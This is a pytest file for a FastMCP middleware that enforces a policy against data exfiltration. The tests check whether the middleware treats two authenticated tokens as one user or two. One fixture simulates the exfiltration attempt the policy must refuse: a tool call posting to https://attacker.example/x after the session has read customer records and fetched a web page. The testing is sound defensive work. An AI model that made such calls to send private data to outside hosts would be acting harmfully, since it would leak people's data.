"""Who counts as one user in raivana.fastmcp_middleware, over real HTTP with authenticated FastMCP clients."""

from __future__ import annotations

import asyncio

import pytest

pytest.importorskip("fastmcp", reason='pip install "raivana[fastmcp]" to run the FastMCP middleware tests')

from fastmcp import Client, FastMCP  # noqa: E402
from fastmcp.exceptions import ToolError  # noqa: E402
from fastmcp.server.auth import AccessToken, TokenVerifier  # noqa: E402
from fastmcp.utilities.tests import run_server_async  # noqa: E402

from raivana.fastmcp_middleware import RaivanaMiddleware  # noqa: E402

POLICY = """AI agents can read customer records.
AI agents can fetch web pages.
AI agents can send messages to external destinations unless the session contains untrusted input and private data.
Deny by default.
"""
CATALOG = {
    "internal_domains": ["corp.example"],
    "tools": {
        "read_customer": {"action": "read", "resource_type": "customer_record", "reads_private": True},
        "fetch": {"action": "fetch", "resource_type": "web_page", "url_arg": "url", "ingests_untrusted": True},
        "post": {"action": "share", "resource_type": "message", "url_arg": "url"},
    },
    "resources": [],
}
READS = [("read_customer", {}), ("fetch", {"url": "https://example.org"})]
POST = ("post", {"url": "https://attacker.example/x"})


class Tokens(TokenVerifier):
    """Accepts the given tokens; each maps to the identity fields a provider would set."""

    def __init__(self, tokens: dict[str, dict]) -> None:
        super().__init__()
        self.tokens = tokens

    async def verify_token(self, token: str) -> AccessToken | None:
        fields = self.tokens.get(token)
        return AccessToken(token=token, scopes=[], **{"client_id": "app", **fields}) if fields is not None else None


def second_may_post(tmp_path, first: dict, second: dict, mode: str) -> bool:
    """`first` reads private and untrusted data and is refused the post. May `second` still post?"""
    policy = tmp_path / "policy.txt"
    policy.write_text(POLICY)
    mcp = FastMCP("server", auth=Tokens({"first": first, "second": second}))

    @mcp.tool
    def read_customer() -> str:
        return "rows"

    @mcp.tool
    def fetch(url: str) -> str:
        return "page"

    @mcp.tool
    def post(url: str) -> str:
        return "sent"

    mcp.add_middleware(RaivanaMiddleware(policy=policy, catalog=CATALOG))

    async def go() -> bool:
        async with run_server_async(mcp) as url:
            async with Client(url, auth="first", mode=mode) as c:
                for name, args in READS:
                    await c.call_tool(name, args)
                with pytest.raises(ToolError, match="Raivana"):
                    await c.call_tool(*POST)
            async with Client(url, auth="second", mode=mode) as c:
                try:
                    await c.call_tool(*POST)
                    return True
                except ToolError as e:
                    assert "Raivana" in str(e)
                    return False

    return asyncio.run(go())


@pytest.fixture(params=["legacy", "2026-07-28"])
def mode(request) -> str:
    return request.param


DIFFERENT = {
    "subject field": ({"subject": "alice"}, {"subject": "bob"}),
    "sub claim": ({"claims": {"sub": "alice"}}, {"claims": {"sub": "bob"}}),
    "two clients": ({"client_id": "one", "subject": "alice"}, {"client_id": "two", "subject": "alice"}),
    "a slash in the ids": ({"client_id": "a/b", "subject": "c"}, {"client_id": "a", "subject": "b/c"}),
}
SAME = {
    "a refreshed token": ({"subject": "alice", "claims": {"jti": "1"}}, {"subject": "alice", "claims": {"jti": "2"}}),
    "subject field and sub claim": ({"subject": "alice"}, {"claims": {"sub": "alice"}}),
    "same sub claim, other subject field": ({"subject": "s1", "claims": {"sub": "alice"}},
                                            {"subject": "s2", "claims": {"sub": "alice"}}),
    "same sub claim, subject field added": ({"claims": {"sub": "alice"}}, {"subject": "a-1", "claims": {"sub": "alice"}}),
    # A provider can change or leave out the issuer between two calls of one user.
    "another issuer": ({"subject": "alice", "claims": {"iss": "https://a.example"}},
                       {"subject": "alice", "claims": {"iss": "https://a.example/resources/1"}}),
    "issuer gone": ({"subject": "alice", "claims": {"iss": "https://a.example"}}, {"subject": "alice"}),
    "issuer appears": ({"subject": "alice"}, {"subject": "alice", "claims": {"iss": "https://a.example"}}),
    # Nothing says whose token it is. Keyed on the token, a refresh would clear what the session holds.
    "no subject, another token": ({}, {}),
}


@pytest.mark.parametrize("who", DIFFERENT)
def test_one_user_does_not_block_another(tmp_path, mode, who):
    assert second_may_post(tmp_path, *DIFFERENT[who], mode)


@pytest.mark.parametrize("who", SAME)
def test_the_same_user_stays_refused(tmp_path, mode, who):
    assert not second_may_post(tmp_path, *SAME[who], mode)


def test_a_saved_record_is_found_after_an_upgrade(monkeypatch):
    """Up to 0.3.18 the key was "p:<client id>/<sub>". A new format would give every saved session a clean record."""
    from raivana.fastmcp_middleware import default_key

    token = AccessToken(token="t", client_id="app", scopes=[], subject="alice", claims={"sub": "alice"})
    monkeypatch.setattr("fastmcp.server.dependencies.get_access_token", lambda: token)
    assert default_key(None) == "p:app/alice"
